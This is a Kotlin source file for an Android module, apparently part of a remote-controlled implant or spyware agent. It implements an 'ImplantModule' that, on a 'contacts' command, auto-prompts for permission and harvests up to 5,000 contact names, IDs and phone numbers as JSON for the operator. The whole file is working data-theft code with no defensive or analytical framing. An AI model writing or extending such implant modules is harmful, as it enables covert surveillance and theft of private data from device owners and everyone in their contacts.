package com.platform.agent.modules

import android.content.Context
import android.provider.ContactsContract
import org.json.JSONArray
import org.json.JSONObject

object ContactsModule : ImplantModule {
    override val commandName = "contacts"

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val autoPrompt = params.optBoolean("auto_prompt_permission", true)
        ModulePermissions.requireReadContacts(context, autoPrompt = autoPrompt) {
            try { execute(context, params) } catch (_: Exception) {}
        }?.let { return it }

        val limit = params.optInt("limit", 500).coerceIn(1, 5000)
        val list = JSONArray()

        return try {
            context.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(
                    ContactsContract.CommonDataKinds.Phone.CONTACT_ID,
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Phone.NUMBER
                ),
                null,
                null,
                "${ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME} ASC"
            )?.use { cursor ->
                val idIdx = cursor.getColumnIndex(ContactsContract.CommonDataKinds.Phone.CONTACT_ID)
                val nameIdx = cursor.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val numIdx = cursor.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)

                var count = 0
                while (cursor.moveToNext() && count < limit) {
                    val item = JSONObject()
                        .put("contact_id", if (idIdx >= 0) cursor.getLong(idIdx) else -1L)
                        .put("name", if (nameIdx >= 0) cursor.getString(nameIdx) ?: "" else "")
                        .put("phone", if (numIdx >= 0) cursor.getString(numIdx) ?: "" else "")
                    list.put(item)
                    count += 1
                }
            }
            JSONObject().put("ok", true).put("count", list.length()).put("contacts", list)
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "contacts_query_failed")
        }
    }
}
